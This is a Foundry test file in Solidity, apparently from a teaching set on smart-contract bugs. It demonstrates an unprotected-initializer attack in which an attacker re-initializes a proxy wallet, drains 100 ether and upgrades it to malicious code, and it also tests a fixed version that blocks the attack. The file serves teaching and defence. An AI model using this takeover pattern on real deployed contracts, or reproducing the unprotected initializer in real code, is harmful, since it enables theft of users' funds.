// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {Test} from "forge-std/Test.sol";
import {SimpleProxy} from "../../src/03-unprotected-initializer/SimpleProxy.sol";
import {VulnerableWalletImpl} from "../../src/03-unprotected-initializer/VulnerableWalletImpl.sol";
import {FixedWalletImpl} from "../../src/03-unprotected-initializer/FixedWalletImpl.sol";

/// @notice Arbitrary code the attacker can upgrade the proxy to once it owns it.
contract MaliciousImpl {
    function pwned() external pure returns (string memory) {
        return "owned by attacker";
    }
}

contract UnprotectedInitializerTest is Test {
    address internal deployer = makeAddr("deployer");
    address internal attacker = makeAddr("attacker");

    function test_exploit_reinitialize_takeOverWallet() public {
        VulnerableWalletImpl impl = new VulnerableWalletImpl();
        vm.prank(deployer);
        address payable proxy = payable(address(
                new SimpleProxy(address(impl), abi.encodeCall(VulnerableWalletImpl.initialize, (deployer)))
            ));
        vm.deal(proxy, 100 ether);
        VulnerableWalletImpl wallet = VulnerableWalletImpl(proxy);
        assertEq(wallet.owner(), deployer);

        // Attacker simply re-runs initialize through the proxy and becomes owner.
        vm.startPrank(attacker);
        wallet.initialize(attacker);
        wallet.withdraw(payable(attacker), 100 ether);
        // ...and can also replace the code permanently.
        wallet.upgradeTo(address(new MaliciousImpl()));
        vm.stopPrank();

        assertEq(attacker.balance, 100 ether, "funds stolen");
        assertEq(MaliciousImpl(proxy).pwned(), "owned by attacker", "proxy logic replaced");
    }

    function test_exploit_uninitializedImplementation_claimable() public {
        VulnerableWalletImpl impl = new VulnerableWalletImpl();
        vm.prank(attacker);
        impl.initialize(attacker);
        assertEq(impl.owner(), attacker, "anyone can own the bare implementation");
    }

    function test_fix_reinitializeReverts() public {
        FixedWalletImpl impl = new FixedWalletImpl();
        vm.prank(deployer);
        address payable proxy =
            payable(address(new SimpleProxy(address(impl), abi.encodeCall(FixedWalletImpl.initialize, (deployer)))));
        vm.deal(proxy, 100 ether);
        FixedWalletImpl wallet = FixedWalletImpl(proxy);

        vm.startPrank(attacker);
        vm.expectRevert(FixedWalletImpl.AlreadyInitialized.selector);
        wallet.initialize(attacker);
        vm.expectRevert(FixedWalletImpl.NotOwner.selector);
        wallet.withdraw(payable(attacker), 100 ether);
        vm.stopPrank();

        assertEq(wallet.owner(), deployer);
        assertEq(proxy.balance, 100 ether);
    }

    function test_fix_implementationLocked() public {
        FixedWalletImpl impl = new FixedWalletImpl();
        vm.prank(attacker);
        vm.expectRevert(FixedWalletImpl.AlreadyInitialized.selector);
        impl.initialize(attacker);
    }

    function test_fix_ownerCanStillOperate() public {
        FixedWalletImpl impl = new FixedWalletImpl();
        address payable proxy =
            payable(address(new SimpleProxy(address(impl), abi.encodeCall(FixedWalletImpl.initialize, (deployer)))));
        vm.deal(proxy, 1 ether);
        vm.prank(deployer);
        FixedWalletImpl(proxy).withdraw(payable(deployer), 1 ether);
        assertEq(deployer.balance, 1 ether);
    }
}
